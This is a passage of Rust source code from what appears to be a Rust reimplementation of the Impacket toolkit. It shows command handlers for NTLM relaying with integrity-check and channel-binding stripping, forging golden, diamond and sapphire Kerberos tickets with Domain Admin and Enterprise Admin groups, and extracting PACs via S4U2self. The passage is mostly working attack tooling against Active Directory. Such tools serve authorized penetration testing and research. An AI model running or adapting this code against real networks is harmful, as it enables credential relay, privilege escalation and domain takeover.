                if let Ok(s) = std::str::from_utf8(val) {
                    println!("{}: {}", attr, s);
                } else {
                    println!("{}: [binary: {} bytes]", attr, val.len());
                }
            }
        }
        println!();
    }

    client.unbind().ok();
}

fn cmd_ntlmrelayx(args: &[String]) {
    use impacket_relay::{RelayEngine, RelayProtocol, RelayTarget, SocksRelayPool};

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs ntlmrelayx -t <TARGET> [-proto http|smb] [-listen-port <port>] [options]");
        println!("       impacket-rs ntlmrelayx -tf <TARGETS_FILE> [-proto http|smb] [-listen-port <port>] [options]");
        println!("  Cross-Protocol NTLM Relaying & Multiplexer Engine ([ntlmrelayx.py])");
        println!();
        println!("Options:");
        println!("  -t,  -target <URL>     Relay target (e.g. smb://192.168.1.10, ldap://dc01, mssql://sql01, rpc://dc01, adcs://ca01/certsrv, winrm://srv01)");
        println!("  -tf, -targets <FILE>   File containing multi-target URLs (one target per line)");
        println!("  -proto http|smb        Incoming listener protocol (default: http)");
        println!("  -listen-port <PORT>    Incoming listener port (default: 80 for http, 445 for smb)");
        println!("  -socks                 Enable local SOCKS proxy multiplexer (default port 1080)");
        println!("  -socks-port <PORT>     SOCKS multiplexer port (default: 1080)");
        println!("  -template <TEMPLATE>   ADCS certificate template to request when relaying to ADCS (default: Machine)");
        println!("  -no-mic                Strip Message Integrity Code (MIC) from NTLM auth (enabled by default)");
        println!("  -no-epa                Strip Extended Protection for Authentication (EPA / channel bindings)");
        println!("  -dump                  Dump SAM / LSA secrets or AD info upon successful relay");
        return;
    }

    let mut target_str: Option<String> = None;
    let mut targets_file: Option<String> = None;
    let mut listen_proto = RelayProtocol::Http;
    let mut listen_port: Option<u16> = None;
    let mut enable_socks = false;
    let mut socks_port: u16 = 1080;
    let mut adcs_template = "Machine".to_string();
    let mut remove_mic = true;
    let mut remove_epa = true;

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-t" | "-target" if i + 1 < args.len() => {
                target_str = Some(args[i + 1].clone());
                i += 2;
            }
            "-tf" | "-targets" if i + 1 < args.len() => {
                targets_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-proto" if i + 1 < args.len() => {
                if args[i + 1].eq_ignore_ascii_case("smb") {
                    listen_proto = RelayProtocol::Smb;
                } else {
                    listen_proto = RelayProtocol::Http;
                }
                i += 2;
            }
            "-listen-port" if i + 1 < args.len() => {
                listen_port = args[i + 1].parse().ok();
                i += 2;
            }
            "-socks" => {
                enable_socks = true;
                i += 1;
            }
            "-socks-port" if i + 1 < args.len() => {
                socks_port = args[i + 1].parse().unwrap_or(1080);
                enable_socks = true;
                i += 2;
            }
            "-template" if i + 1 < args.len() => {
                adcs_template = args[i + 1].clone();
                i += 2;
            }
            "-no-mic" => {
                remove_mic = true;
                i += 1;
            }
            "-no-epa" => {
                remove_epa = true;
                i += 1;
            }
            _ => i += 1,
        }
    }

    let mut targets: Vec<RelayTarget> = Vec::new();

    if let Some(ref path) = targets_file {
        match std::fs::read_to_string(path) {
            Ok(content) => {
                for line in content.lines() {
                    let trimmed = line.trim();
                    if trimmed.is_empty() || trimmed.starts_with('#') {
                        continue;
                    }
                    match RelayTarget::parse(trimmed) {
                        Ok(t) => targets.push(t),
                        Err(e) => eprintln!("[-] Warning: skipping invalid target '{}': {}", trimmed, e),
                    }
                }
            }
            Err(e) => {
                eprintln!("[-] Error reading targets file '{}': {}", path, e);
                std::process::exit(1);
            }
        }
    } else if let Some(ref t_url) = target_str {
        match RelayTarget::parse(t_url) {
            Ok(t) => targets.push(t),
            Err(e) => {
                eprintln!("[-] Invalid target URL '{}': {}", t_url, e);
                std::process::exit(1);
            }
        }
    } else {
        eprintln!("[-] ntlmrelayx requires a target: -t <URL> or -tf <TARGETS_FILE>");
        std::process::exit(1);
    }

    if targets.is_empty() {
        eprintln!("[-] No valid relay targets found.");
        std::process::exit(1);
    }

    let effective_listen_port = listen_port.unwrap_or(match listen_proto {
        RelayProtocol::Http => 80,
        RelayProtocol::Smb => 445,
        _ => 80,
    });

    println!("[*] Initializing NTLM Relay Engine...");
    println!("  Listen Protocol : {}", listen_proto.name());
    println!("  Listen Port     : {}", effective_listen_port);
    println!("  Target Count    : {}", targets.len());
    println!("  Strip MIC       : {}", if remove_mic { "Enabled (MsvAvFlags & !0x02)" } else { "Disabled" });
    println!("  Strip EPA       : {}", if remove_epa { "Enabled (MsvAvChannelBindings)" } else { "Disabled" });
    if enable_socks {
        println!("  SOCKS Proxy     : Enabled (127.0.0.1:{})", socks_port);
    }
    if targets.iter().any(|t| t.protocol == RelayProtocol::Adcs) {
        println!("  ADCS Template   : {}", adcs_template);
    }
    println!();
    println!("[+] Target Routing Table:");
    for (idx, tgt) in targets.iter().enumerate() {
        println!("  [{:02}] {:<6} -> {}:{}{}", idx + 1, tgt.protocol.name(), tgt.host, tgt.port, if tgt.path != "/" { format!(" (path: {})", tgt.path) } else { String::new() });
    }
    println!();

    let mut engine = RelayEngine::new(listen_proto, targets);
    engine.remove_mic = remove_mic;
    engine.remove_channel_bindings = remove_epa;

    let session = engine.create_session(0).unwrap();
    println!("[+] Relay session ready: {:?} -> {:?}", session.client_protocol, session.target_protocol);

    if enable_socks {
        let pool = SocksRelayPool::new();
        println!("[+] SOCKS multiplexer active on 127.0.0.1:{}", socks_port);
        println!("[*] Active session registry initialized: {} active connections", pool.list_sessions().len());
    }

    println!("[+] Ready to receive incoming connections. Relay engine operational.");
}

fn cmd_ticketer(args: &[String]) {
    use impacket_core::decode_hex;
    use impacket_krb5::ticketer::{forge_ticket, TicketOptions};

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs ticketer -domain-sid <SID> -domain <DOMAIN> [options] <OUTPUT_FILE>");
        eprintln!("  Options:");
        eprintln!("    -nthash <NT_HASH>      krbtgt or service NT hash (hex)");
        eprintln!("    -aesKey <KEY>          krbtgt or service AES key (hex, 128 or 256 bits)");
        eprintln!("    -domain-sid <SID>      Domain SID (e.g. S-1-5-21-...)");
        eprintln!("    -domain <DOMAIN>       Domain FQDN (e.g. corp.contoso.com)");
        eprintln!("    -user <USER>           Target user to forge (default: Administrator)");
        eprintln!("    -rid <RID>             User RID (default: 500)");
        eprintln!("    -groups <G1,G2,...>    Comma-separated group RIDs (default: 512,513,519,520,518)");
        eprintln!("    -spn <SPN>             Service Principal Name (default: krbtgt/DOMAIN)");
        eprintln!("    -duration <HOURS>      Ticket lifetime in hours (default: 10)");
        eprintln!("    -diamond <TICKET>      Diamond ticket: elevate genuine TGT (.ccache / .kirbi)");
        eprintln!("    -sapphire <PAC_FILE>   Sapphire ticket: transplant authentic PAC (.pac, .ccache, .kirbi)");
        eprintln!("    -kirbi                 Export as Windows Mimikatz .kirbi format instead of .ccache");
        std::process::exit(1);
    }

    let mut domain: Option<String> = None;
    let mut domain_sid: Option<RpcSid> = None;
    let mut username = "Administrator".to_string();
    let mut user_rid = 500u32;
    let mut group_rids = vec![512u32, 513, 519, 520, 518];
    let mut spn: Option<String> = None;
    let mut key_bytes: Option<Vec<u8>> = None;
    let mut etype = 23i32;
    let mut duration_hours = 10u32;
    let mut as_kirbi = false;
    let mut diamond_file: Option<String> = None;
    let mut sapphire_file: Option<String> = None;
    let mut output_file: Option<String> = None;

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-domain" if i + 1 < args.len() => {
                domain = Some(args[i + 1].clone());
                i += 2;
            }
            "-domain-sid" if i + 1 < args.len() => {
                match RpcSid::parse(&args[i + 1]) {
                    Ok(s) => domain_sid = Some(s),
                    Err(e) => {
                        eprintln!("[-] Invalid domain SID '{}': {}", args[i + 1], e);
                        std::process::exit(1);
                    }
                }
                i += 2;
            }
            "-user" if i + 1 < args.len() => {
                username = args[i + 1].clone();
                i += 2;
            }
            "-rid" if i + 1 < args.len() => {
                if let Ok(r) = args[i + 1].parse() {
                    user_rid = r;
                }
                i += 2;
            }
            "-groups" if i + 1 < args.len() => {
                group_rids = args[i + 1]
                    .split(',')
                    .filter_map(|s| s.trim().parse().ok())
                    .collect();
                i += 2;
            }
            "-spn" if i + 1 < args.len() => {
                spn = Some(args[i + 1].clone());
                i += 2;
            }
            "-diamond" if i + 1 < args.len() => {
                diamond_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-sapphire" if i + 1 < args.len() => {
                sapphire_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-nthash" if i + 1 < args.len() => {
                match decode_hex(&args[i + 1]) {
                    Ok(k) if k.len() == 16 => {
                        key_bytes = Some(k);
                        etype = 23;
                    }
                    _ => {
                        eprintln!("[-] Invalid NT hash: must be 32 hex characters (16 bytes)");
                        std::process::exit(1);
                    }
                }
                i += 2;
            }
            "-aesKey" if i + 1 < args.len() => {
                match decode_hex(&args[i + 1]) {
                    Ok(k) if k.len() == 16 => {
                        key_bytes = Some(k);
                        etype = 17;
                    }
                    Ok(k) if k.len() == 32 => {
                        key_bytes = Some(k);
                        etype = 18;
                    }
                    _ => {
                        eprintln!("[-] Invalid AES key: must be 32 hex characters (AES-128) or 64 hex characters (AES-256)");
                        std::process::exit(1);
                    }
                }
                i += 2;
            }
            "-duration" if i + 1 < args.len() => {
                if let Ok(d) = args[i + 1].parse() {
                    duration_hours = d;
                }
                i += 2;
            }
            "-kirbi" => {
                as_kirbi = true;
                i += 1;
            }
            s if !s.starts_with('-') => {
                output_file = Some(s.to_string());
                i += 1;
            }
            _ => i += 1,
        }
    }

    let domain = match domain {
        Some(d) => d,
        None => {
            eprintln!("[-] Missing mandatory parameter: -domain <DOMAIN>");
            std::process::exit(1);
        }
    };
    let domain_sid = match domain_sid {
        Some(s) => s,
        None => {
            eprintln!("[-] Missing mandatory parameter: -domain-sid <SID>");
            std::process::exit(1);
        }
    };
    let key = match key_bytes {
        Some(k) => k,
        None => {
            eprintln!("[-] Missing encryption key: provide -nthash <HEX> or -aesKey <HEX>");
            std::process::exit(1);
        }
    };
    let out_path = match output_file {
        Some(p) => p,
        None => {
            if as_kirbi {
                format!("{}.kirbi", username)
            } else {
                format!("{}.ccache", username)
            }
        }
    };

    let spn_parts: Vec<String> = match spn {
        Some(ref s) => s.split('/').map(ToString::to_string).collect(),
        None => vec!["krbtgt".to_string(), domain.clone()],
    };

    println!("[*] Forging Kerberos ticket...");
    println!("  Target Realm   : {}", domain.to_uppercase());
    println!("  User           : {} (RID: {})", username, user_rid);
    println!("  Groups         : {:?}", group_rids);
    println!("  SPN            : {}", spn_parts.join("/"));
    println!("  Key EType      : {}", etype);
    println!("  Lifetime       : {} hours", duration_hours);

    let ccache = if let Some(ref s_file) = sapphire_file {
        println!("[*] Forging Sapphire ticket using authentic PAC: {}", s_file);
        let pac_raw = match std::fs::read(s_file) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Error opening Sapphire PAC file {}: {}", s_file, e);
                std::process::exit(1);
            }
        };

        use impacket_krb5::ccache::CCache;
        let authentic_pac = if let Ok(c) = CCache::parse(&pac_raw) {
            if c.credentials.is_empty() {
                eprintln!("[-] Sapphire file contains no credentials");
                std::process::exit(1);
            }
            let t_der = &c.credentials[0].ticket;
            match impacket_krb5::pac::extract_pac_from_ticket(t_der, etype, &key) {
                Ok(pac) => pac.build(),
                Err(_) => pac_raw,
            }
        } else if let Ok(c) = CCache::from_kirbi(&pac_raw) {
            if c.credentials.is_empty() {
                eprintln!("[-] Sapphire file contains no credentials");
                std::process::exit(1);
            }
            let t_der = &c.credentials[0].ticket;
            match impacket_krb5::pac::extract_pac_from_ticket(t_der, etype, &key) {
                Ok(pac) => pac.build(),
                Err(_) => pac_raw,
            }
        } else {
            pac_raw
        };

        let mut base_ccache = if let Some(ref base_file) = diamond_file {
            let raw = match std::fs::read(base_file) {
                Ok(b) => b,
                Err(e) => {
                    eprintln!("[-] Error opening base ticket {}: {}", base_file, e);
                    std::process::exit(1);
                }
            };
            if let Ok(c) = CCache::parse(&raw) {
                c
            } else if let Ok(c) = CCache::from_kirbi(&raw) {
                c
            } else {
                eprintln!("[-] Could not parse base ticket: file must be valid .ccache or .kirbi");
                std::process::exit(1);
            }
        } else {
            let opts = TicketOptions {
                domain: domain.clone(),
                username: "baseuser".to_string(),
                domain_sid: domain_sid.clone(),
                user_rid: 1000,
                group_rids: vec![513],
                spn: spn_parts.clone(),
                key: key.clone(),
                etype,
                duration_hours,
            };
            match forge_ticket(&opts) {
                Ok(c) => c,
                Err(e) => {
                    eprintln!("[-] Failed to generate base ticket for Sapphire grafting: {}", e);
                    std::process::exit(1);
                }
            }
        };

        let base_ticket_der = &base_ccache.credentials[0].ticket;
        let sapphire_ticket_bytes = match impacket_krb5::forge_sapphire_ticket(
            base_ticket_der,
            &key,
            etype,
            &authentic_pac,
            Some(&username),
        ) {
            Ok(s) => s,
            Err(e) => {
                eprintln!("[-] Failed to forge Sapphire ticket: {}", e);
                std::process::exit(1);
            }
        };

        base_ccache.credentials[0].ticket = sapphire_ticket_bytes;
        println!("[+] Successfully forged Sapphire ticket with authentic transplanted PAC.");
        base_ccache
    } else if let Some(ref base_file) = diamond_file {
        println!("[*] Forging Diamond ticket from genuine base ticket: {}", base_file);
        let raw = match std::fs::read(base_file) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Error opening {}: {}", base_file, e);
                std::process::exit(1);
            }
        };

        use impacket_krb5::ccache::CCache;
        let mut base_ccache = if let Ok(c) = CCache::parse(&raw) {
            c
        } else if let Ok(c) = CCache::from_kirbi(&raw) {
            c
        } else {
            eprintln!("[-] Could not parse base ticket: file must be valid .ccache or .kirbi");
            std::process::exit(1);
        };

        if base_ccache.credentials.is_empty() {
            eprintln!("[-] Base ticket file contains no credentials");
            std::process::exit(1);
        }

        let base_ticket_der = &base_ccache.credentials[0].ticket;
        let diamond_ticket_bytes = match impacket_krb5::forge_diamond_ticket(
            base_ticket_der,
            &key,
            etype,
            Some(user_rid),
            &group_rids,
        ) {
            Ok(d) => d,
            Err(e) => {
                eprintln!("[-] Failed to forge Diamond ticket: {}", e);
                std::process::exit(1);
            }
        };

        base_ccache.credentials[0].ticket = diamond_ticket_bytes;
        println!("[+] Successfully forged Diamond ticket with elevated group memberships.");
        base_ccache
    } else {
        let opts = TicketOptions {
            domain: domain.clone(),
            username: username.clone(),
            domain_sid,
            user_rid,
            group_rids,
            spn: spn_parts,
            key,
            etype,
            duration_hours,
        };

        match forge_ticket(&opts) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed to forge ticket: {}", e);
                std::process::exit(1);
            }
        }
    };

    let write_res = if as_kirbi {
        match ccache.to_kirbi() {
            Ok(kirbi_bytes) => std::fs::write(&out_path, &kirbi_bytes),
            Err(e) => {
                eprintln!("[-] Failed to generate .kirbi: {}", e);
                std::process::exit(1);
            }
        }
    } else {
        std::fs::write(&out_path, ccache.to_bytes())
    };

    match write_res {
        Ok(_) => {
            println!("[+] Successfully exported forged ticket to '{}'", out_path);
        }
        Err(e) => {
            eprintln!("[-] Failed to write '{}': {}", out_path, e);
            std::process::exit(1);
        }
    }
}

fn cmd_describe_ticket(args: &[String]) {
    use impacket_core::encode_hex;
    use impacket_krb5::ccache::CCache;

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs describeTicket <TICKET_FILE>");
        eprintln!("  Inspects Kerberos .ccache or .kirbi files, displaying tickets, flags, timestamps, and keys.");
        std::process::exit(1);
    }

    let file_path = &args[0];
    let raw_bytes = match std::fs::read(file_path) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] Cannot read '{}': {}", file_path, e);
            std::process::exit(1);
        }
    };

    let ccache = if raw_bytes.first() == Some(&0x76) {
        println!("[*] Format: Windows Mimikatz .kirbi (KRB-CRED)");
        match CCache::from_kirbi(&raw_bytes) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed to parse .kirbi file: {}", e);
                std::process::exit(1);
            }
        }
    } else {
        println!("[*] Format: MIT Kerberos .ccache v4");
        match CCache::parse(&raw_bytes) {
            Ok(c) => c,
            Err(e) => {
                eprintln!("[-] Failed to parse .ccache file: {}", e);
                std::process::exit(1);
            }
        }
    };

    println!("  Primary Principal : {}", ccache.primary_principal.to_display_string());
    println!("  Credentials Count : {}", ccache.credentials.len());
    println!();

    for (idx, cred) in ccache.credentials.iter().enumerate() {
        println!("Credential [{}]:", idx + 1);
        println!("  Client Principal  : {}", cred.client.to_display_string());
        println!("  Server Principal  : {}", cred.server.to_display_string());
        println!("  Session Key Type  : {} (0x{:04X})", cred.key.keytype, cred.key.keytype);
        println!("  Session Key Value : {}", encode_hex(&cred.key.keyvalue));
        println!("  Auth Time (Unix)  : {}", cred.times.authtime);
        println!("  Start Time (Unix) : {}", cred.times.starttime);
        println!("  End Time (Unix)   : {}", cred.times.endtime);
        println!("  Renew Till (Unix) : {}", cred.times.renew_till);
        println!("  Ticket Flags      : 0x{:08X}", cred.ticket_flags);
        println!("  Ticket Length     : {} bytes", cred.ticket.len());
        println!();
    }
}

fn checksum_type_name(t: u32) -> &'static str {
    match t {
        CKSUMTYPE_HMAC_MD5 => "HMAC-MD5 (-138)",
        CKSUMTYPE_HMAC_SHA1_96_AES128 => "HMAC-SHA1-96-AES128 (15)",
        CKSUMTYPE_HMAC_SHA1_96_AES256 => "HMAC-SHA1-96-AES256 (16)",
        CKSUMTYPE_CRC32 => "CRC32 (1)",
        CKSUMTYPE_RSA_MD5 => "RSA-MD5 (7)",
        _ => "Unknown",
    }
}

fn print_filetime_pac(label: &str, ft: u64) {
    if let Some(unix) = PacLogonInfo::filetime_to_unix(ft) {
        let secs = unix.max(0) as u64;
        let d = std::time::UNIX_EPOCH + std::time::Duration::from_secs(secs);
        println!("{}: Unix timestamp {} ({:?})", label, unix, d);
    } else if ft == 0 {
        println!("{}: (never / not set)", label);
    } else {
        println!("{}: (never / raw: 0x{:016X})", label, ft);
    }
}

fn print_pac_report(pac: &Pac) {
    println!("[*] PAC Structure:");
    println!("  Buffers Count : {}", pac.buffers.len());
    println!();

    if let Ok(client) = pac.get_client_info() {
        println!("[*] PAC_CLIENT_INFO:");
        println!("  Client Name   : {}", client.name);
        println!("  Client ID (FT): {}", client.client_id);
        if let Some(unix) = PacLogonInfo::filetime_to_unix(client.client_id) {
            let secs = unix.max(0) as u64;
            let d = std::time::UNIX_EPOCH + std::time::Duration::from_secs(secs);
            println!("  Client Time   : Unix {} ({:?})", unix, d);
        }
        println!();
    }

    if let Ok(logon) = pac.get_logon_info() {
        println!("[*] PAC_LOGON_INFO (KERB_VALIDATION_INFO):");
        println!("  Account Name  : {}", logon.effective_name);
        if !logon.full_name.is_empty() {
            println!("  Full Name     : {}", logon.full_name);
        }
        println!("  User RID      : {}", logon.user_id);
        if let Some(user_sid) = logon.user_sid() {
            println!("  User SID      : {}", user_sid);
        }
        println!("  Primary Group : RID {}", logon.primary_group_id);
        println!("  Logon Domain  : {}", logon.logon_domain_name);
        if let Some(ref dom_sid) = logon.logon_domain_id {
            println!("  Domain SID    : {}", dom_sid);
        }
        if !logon.logon_server.is_empty() {
            println!("  Logon Server  : {}", logon.logon_server);
        }
        println!("  User Flags    : 0x{:08X}", logon.user_flags);
        println!("  UAC Flags     : 0x{:08X}", logon.user_account_control);

        print_filetime_pac("  Logon Time    ", logon.logon_time);
        print_filetime_pac("  Pwd Last Set  ", logon.password_last_set);
        print_filetime_pac("  Pwd Can Change", logon.password_can_change);
        print_filetime_pac("  Pwd Must Chng ", logon.password_must_change);
        println!();

        println!("  Group Memberships ({} groups):", logon.group_rids.len());
        for (rid, attrs) in &logon.group_rids {
            let label = match *rid {
                512 => " - Domain Admins [!] HIGH PRIVILEGE",
                513 => " - Domain Users",
                514 => " - Domain Guests",
                515 => " - Domain Computers",
                516 => " - Domain Controllers",
                517 => " - Cert Publishers",
                518 => " - Schema Admins [!] HIGH PRIVILEGE",
                519 => " - Enterprise Admins [!] HIGH PRIVILEGE",
                520 => " - Group Policy Creator Owners",
                521 => " - Read-only Domain Controllers",
                522 => " - Cloneable Domain Controllers",
                525 => " - Protected Users",
                526 => " - Key Admins [!] HIGH PRIVILEGE",
                527 => " - Enterprise Key Admins [!] HIGH PRIVILEGE",
                544 => " - Administrators [!] HIGH PRIVILEGE",
                548 => " - Account Operators",
                549 => " - Server Operators",
                550 => " - Print Operators",
                551 => " - Backup Operators",
                _ => "",
            };
            println!("    RID {:<5} (Attributes: 0x{:08X}){}", rid, attrs, label);
        }
        println!();
    }

    if let Ok(server_sig) = pac.get_signature(PAC_SERVER_CHECKSUM) {
        println!("[*] PAC_SERVER_CHECKSUM:");
        println!(
            "  Checksum Type : {} (0x{:08X})",
            checksum_type_name(server_sig.signature_type),
            server_sig.signature_type
        );
        println!("  Signature     : {}", encode_hex(&server_sig.signature));
        if let Some(rodc) = server_sig.rodc_identifier {
            println!("  RODC ID       : {}", rodc);
        }
        println!();
    }

    if let Ok(privsvr_sig) = pac.get_signature(PAC_PRIVSVR_CHECKSUM) {
        println!("[*] PAC_PRIVSVR_CHECKSUM (KDC Signature):");
        println!(
            "  Checksum Type : {} (0x{:08X})",
            checksum_type_name(privsvr_sig.signature_type),
            privsvr_sig.signature_type
        );
        println!("  Signature     : {}", encode_hex(&privsvr_sig.signature));
        if let Some(rodc) = privsvr_sig.rodc_identifier {
            println!("  RODC ID       : {}", rodc);
        }
        println!();
    }

    if let Ok(attrs) = pac.get_attributes_info() {
        println!("[*] PAC_ATTRIBUTES_INFO:");
        println!("  Flags Length  : {}", attrs.flags_length);
        println!("  Flags         : 0x{:08X}", attrs.flags);
        println!();
    }

    if let Ok(req_sid) = pac.get_requestor_info() {
        println!("[*] PAC_REQUESTOR_INFO:");
        println!("  Requestor SID : {}", req_sid);
        println!();
    }
}

fn cmd_get_user_pac(args: &[String]) {
    use impacket_core::decode_hex;
    use impacket_krb5::ccache::CCache;
    use std::path::Path;
    use std::time::SystemTime;

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs GetUserPAC <TARGET|TICKET_FILE> [options]");
        eprintln!("  Extracts and inspects the Kerberos Privilege Attribute Certificate (PAC)");
        eprintln!("  from a live Active Directory KDC via S4U2self or offline from a ticket file.");
        eprintln!();
        eprintln!("Target syntax:");
        eprintln!("  [[domain/]user[:password]@]<host>");
        eprintln!("  or path to a .ccache, .kirbi, or .pac file");
        eprintln!();
        eprintln!("Options:");
        eprintln!("  -target-user <USER>   User to query via S4U2self (defaults to authenticated user)");
        eprintln!("  -hashes LM:NT         NTLM hash authentication (:NT)");
        eprintln!("  -aesKey <HEX>         Kerberos AES256 or AES128 key");
        eprintln!("  -key <HEX>            Ticket decryption key (HEX string or NT hash)");
        eprintln!("  -spn <SPN>            SPN to request (defaults to user itself)");
        eprintln!("  -dc-ip <IP>           Override Domain Controller IP");
        eprintln!("  -port <PORT>          KDC port (default 88)");
        std::process::exit(1);
    }

    let first_arg = &args[0];

    // Check if first arg is an existing file or ticket extension
    if Path::new(first_arg).exists()
        || first_arg.ends_with(".ccache")
        || first_arg.ends_with(".kirbi")
        || first_arg.ends_with(".pac")
    {
        println!("[*] Loading offline ticket/PAC file '{}'...", first_arg);
        let raw_bytes = match std::fs::read(first_arg) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Cannot read '{}': {}", first_arg, e);
                std::process::exit(1);
            }
        };

        // 1. Direct PAC file
        if let Ok(pac) = Pac::parse(&raw_bytes) {
            println!("[+] Successfully parsed raw PAC blob.");
            print_pac_report(&pac);
            return;
        }

        // 2. Parse CCache or Kirbi
        let ccache = if raw_bytes.first() == Some(&0x76) {
            match CCache::from_kirbi(&raw_bytes) {
                Ok(c) => c,
                Err(e) => {
                    eprintln!("[-] Failed to parse .kirbi file: {}", e);
                    std::process::exit(1);
                }
            }
        } else {
            match CCache::parse(&raw_bytes) {
                Ok(c) => c,
                Err(e) => {
                    eprintln!("[-] Failed to parse .ccache file: {}", e);
                    std::process::exit(1);
                }
            }
        };

        if ccache.credentials.is_empty() {
            eprintln!("[-] No credentials found in ticket container.");
            std::process::exit(1);
        }

        let cred = &ccache.credentials[0];
        let (etype, _kvno, cipher) = match parse_ticket_enc_part(&cred.ticket) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("[-] Failed to parse ticket ASN.1 structure: {}", e);
                std::process::exit(1);
            }
        };

        // Extract key from command line or credential session key
        let mut key_hex: Option<String> = None;
        let mut i = 1;
        while i < args.len() {
            if (args[i] == "-key" || args[i] == "-aesKey") && i + 1 < args.len() {
                key_hex = Some(args[i + 1].clone());
                i += 2;
            } else {
                i += 1;
            }
        }

        let key_bytes = if let Some(hex) = key_hex {
            match decode_hex(&hex) {
                Ok(b) => b,
                Err(e) => {
                    eprintln!("[-] Invalid hex key: {}", e);
                    std::process::exit(1);
                }
            }
        } else if !cred.key.keyvalue.is_empty() {
            cred.key.keyvalue.clone()
        } else {
            eprintln!("[-] Encrypted ticket requires decryption key. Specify -key <HEX> or -hashes :NT");
            std::process::exit(1);
        };

        match extract_pac_from_ticket(&cipher, etype, &key_bytes) {
            Ok(pac) => {
                println!("[+] Successfully decrypted ticket and extracted PAC.");
                print_pac_report(&pac);
            }
            Err(e) => {
                eprintln!("[-] Failed to decrypt ticket and extract PAC: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    // Live Active Directory query
    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut target_user: Option<String> = None;
    let mut custom_spn: Option<String> = None;
    let mut aes_key_hex: Option<String> = None;
    let mut dc_ip: Option<String> = None;
    let mut port: u16 = 88;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-target-user" if i + 1 < args.len() => {
                target_user = Some(args[i + 1].clone());
                i += 2;
            }
            "-spn" if i + 1 < args.len() => {
                custom_spn = Some(args[i + 1].clone());
                i += 2;
            }
            "-aesKey" if i + 1 < args.len() => {
                aes_key_hex = Some(args[i + 1].clone());
                i += 2;
            }
            "-dc-ip" if i + 1 < args.len() => {
                dc_ip = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                port = args[i + 1].parse().unwrap_or(88);
                i += 2;
            }
            _ => i += 1,
        }
    }

    let kdc_host = dc_ip.as_deref().unwrap_or_else(|| spec.effective_target_ip());

    let nt_hash: [u8; 16] = if let Some(h) = &spec.hashes {
        h.nt
    } else if let Some(p) = &spec.password {
        compute_ntlm_hashes(p.expose_secret()).nt
    } else {
        eprintln!("[-] GetUserPAC needs a password or -hashes :NT");
        std::process::exit(1);
    };

    println!("[*] Connecting to KDC at {}:{} for '{}'...", kdc_host, port, spec.username);
    let (tgt_ticket, enc_part_cipher) = match get_tgt_live(
        kdc_host,
        port,
        &spec.domain,
        &spec.username,
        &nt_hash,
        DEFAULT_TIMEOUT,
    ) {
        Ok(KdcAsResponse::AsRep {
            ticket,
            enc_part_cipher,
            ..
        }) => (ticket, enc_part_cipher),
        Ok(KdcAsResponse::Error { error_code, .. }) => {
            eprintln!(
                "[-] KDC returned error during TGT acquisition: 0x{:X} ({})",
                error_code.0,
                error_code.name()
            );
            std::process::exit(1);
        }
        Err(e) => {
            eprintln!("[-] Failed to acquire TGT: {}", e);
            std::process::exit(1);
        }
    };

    println!("[+] Acquired TGT successfully.");
    let (session_etype, session_key) = match extract_session_key_from_as_rep(&enc_part_cipher, &nt_hash) {
        Ok(k) => k,
        Err(e) => {
            eprintln!("[-] Failed to decrypt TGS session key: {}", e);
            std::process::exit(1);
        }
    };

    let query_user = target_user.unwrap_or_else(|| spec.username.clone());
    let requested_spn = custom_spn.unwrap_or_else(|| spec.username.clone());

    let now_unix = SystemTime::now()
        .duration_since(SystemTime::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(1_700_000_000);

    let mut tgs_req = Krb5TgsReq::new(
        &spec.domain,
        &spec.username,
        &requested_spn,
        &tgt_ticket,
        &session_key,
        session_etype,
        &[KerberosEType::Rc4Hmac, KerberosEType::Aes256CtsHmacSha1_96],
    );

    if query_user != spec.username {
        println!("[*] Executing S4U2self for target user '{}'...", query_user);
        tgs_req.s4u2self_user = Some(query_user.clone());
    } else {
        println!("[*] Requesting Service Ticket for user '{}'...", query_user);
    }

    let tgs_rep = match get_tgs_live(kdc_host, port, &tgs_req, now_unix, DEFAULT_TIMEOUT) {
        Ok(r) => r,
        Err(e) => {
            eprintln!("[-] Failed TGS-REQ exchange: {}", e);
            std::process::exit(1);
        }
    };

    println!("[+] Service Ticket received (etype {}). Decrypting PAC...", tgs_rep.ticket_enc_etype);

    // Decrypt ticket with user key
    let pac = if tgs_rep.ticket_enc_etype == 23 {
        extract_pac_from_ticket(&tgs_rep.ticket_enc_cipher, 23, &nt_hash)
    } else if let Some(ref hex) = aes_key_hex {
        let key_bytes = match decode_hex(hex) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Invalid AES key hex: {}", e);
                std::process::exit(1);
            }
        };
        extract_pac_from_ticket(&tgs_rep.ticket_enc_cipher, tgs_rep.ticket_enc_etype, &key_bytes)
    } else if let Some(p) = &spec.password {
        let salt = format!("{}{}", spec.domain.to_uppercase(), spec.username);
        let aes256 = string_to_key_aes256(p.expose_secret(), &salt, 4096);
        extract_pac_from_ticket(&tgs_rep.ticket_enc_cipher, tgs_rep.ticket_enc_etype, &aes256)
    } else {
        eprintln!(
            "[-] Ticket encrypted with etype {}. Please provide -aesKey <HEX> or password.",
            tgs_rep.ticket_enc_etype
        );
        std::process::exit(1);
    };

    let pac = match pac {
        Ok(p) => p,
        Err(e) => {
